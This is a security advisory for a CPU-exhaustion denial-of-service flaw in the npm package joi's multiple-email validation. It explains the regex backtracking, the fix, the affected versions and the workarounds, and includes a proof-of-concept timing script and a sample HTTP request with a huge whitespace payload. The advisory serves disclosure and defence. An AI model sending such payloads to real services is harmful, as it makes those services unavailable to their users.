---
id: "ghsa-4528-x5fx-h6hg"
title: "GHSA-4528-x5fx-h6hg: joi: quadratic-time split in `string().email({ multiple: true })` allows denial of service"
aliases:
  - "GHSA-4528-x5fx-h6hg"
  - "CVE-2026-118772"
order: 79738969
ghsa:
  id: "GHSA-4528-x5fx-h6hg"
  severity: "HIGH"
  published: "2026-10-30T23:10:23Z"
  modified: "2026-10-30T23:10:23Z"
  ecosystems:
    - "npm"
  packages:
    - "joi"
    - "@hapi/joi"
  cwes:
    - "CWE-1333"
---

# GHSA-4528-x5fx-h6hg: joi: quadratic-time split in \`string().email(\{ multiple: true \})\` allows denial of service

| Field | Value |
| --- | --- |
| Advisory | GHSA-4528-x5fx-h6hg |
| Aliases | CVE-2026-118772 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-1333](https://cwe.mitre.org/data/definitions/1333.html) |
| Published | 2026-10-30T23:10:23Z |
| Modified | 2026-10-30T23:10:23Z |
| Reviewed by GitHub | 2026-10-30T23:10:23Z |
| Published by NVD | 2026-10-29T19:17:19Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | joi | introduced 17.1.1, fixed 17.13.9 |  |
| npm | @hapi/joi | introduced 16.0.0, last_affected 17.1.1 |  |
| npm | joi | introduced 18.0.0, fixed 18.3.1 |  |

## Details

##### Summary

`Joi.string().email({ multiple: true })` takes quadratic time to split a value that contains a long run of whitespace. One request with 100 KB of spaces blocks the Node.js event loop for several seconds, which causes a denial of service.

##### Details

When the `multiple` option is set, the `email` rule splits the value into addresses with a regular expression that removes whitespace on each side of the separator:

```js
const regex = new RegExp(`\\s*[${options.separator ? escapeRegex(options.separator) : ','}]\\s*`);
// ...
const emails = options.multiple ? value.split(regex) : [value];
```

`String.prototype.split` tries a match at each position of the value. At each position inside a whitespace run, the leading `\s*` reads the rest of the run, does not find a separator, and backtracks through all of it. A run of `n` whitespace characters without a separator therefore costs `n²` steps. This applies to the default separator and to all custom `separator` values.

The fix lets the leading whitespace match start only at the beginning of a whitespace run, so the split is linear:

```js
const regex = new RegExp(`(?:(?<!\\s)\\s+)?[${options.separator ? escapeRegex(options.separator) : ','}]\\s*`);
```

The split results do not change. The regular expression is now built only when `multiple` is set.

Every `joi` release from `17.1.1` up to and including `17.13.8`, and from `18.0.0` up to and including `18.3.0`, is affected. Every `@hapi/joi` release from `16.0.0` is affected.

Workarounds for users who cannot upgrade:

- Add `.max()` before `.email()`, for example `Joi.string().max(1000).email({ multiple: true })`. The `max` rule then rejects long values before the `email` rule runs.
- Do not use the `abortEarly: false` option with this schema. With `abortEarly: false`, the `email` rule runs even when the `max` rule fails.
- Do not use `.trim()` as a workaround. It removes only the whitespace at the start and at the end of the value.

##### Proof of concept

```js
const Joi = require('joi');

const schema = Joi.string().email({ multiple: true });
for (const n of [25000, 50000, 100000, 200000]) {
    const start = Date.now();
    schema.validate(' '.repeat(n));
    console.log(`${n} spaces: ${Date.now() - start} ms`);
}
```

Output on `joi@18.3.0` (Node.js 26):

```text
25000 spaces: 244 ms
50000 spaces: 887 ms
100000 spaces: 3349 ms
200000 spaces: 13579 ms
```

Output on the patched version:

```text
25000 spaces: 0 ms
50000 spaces: 0 ms
100000 spaces: 0 ms
200000 spaces: 1 ms
```

Over HTTP, send the whitespace in a field that the route validates with this schema:

```http
POST /invite HTTP/1.1
Content-Type: application/json

{"emails": "<100000 spaces>"}
```

##### Impact

This is a denial of service by CPU exhaustion. It affects each application that validates untrusted input with `Joi.string().email({ multiple: true })` and that has no length limit before the `email` rule. One request with 100 KB of whitespace blocks the Node.js event loop for several seconds, and the server cannot process other requests during that time. The attacker needs no authentication when the route is public, and a small number of concurrent requests can keep the service unavailable.

## References

- WEB: <https://github.com/hapijs/joi/security/advisories/GHSA-4528-x5fx-h6hg>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-118772>
- WEB: <https://github.com/hapijs/joi/pull/3162>
- WEB: <https://github.com/hapijs/joi/pull/3163>
- WEB: <https://github.com/hapijs/joi/commit/03dc1d909818503b06240dadc81e9227ed2649cf>
- WEB: <https://github.com/hapijs/joi/commit/807858d7480f5075b0610817e3e44230890fb18e>
- PACKAGE: <https://github.com/hapijs/joi>
- WEB: <https://github.com/hapijs/joi/releases/tag/v17.13.9>
- WEB: <https://github.com/hapijs/joi/releases/tag/v18.3.1>
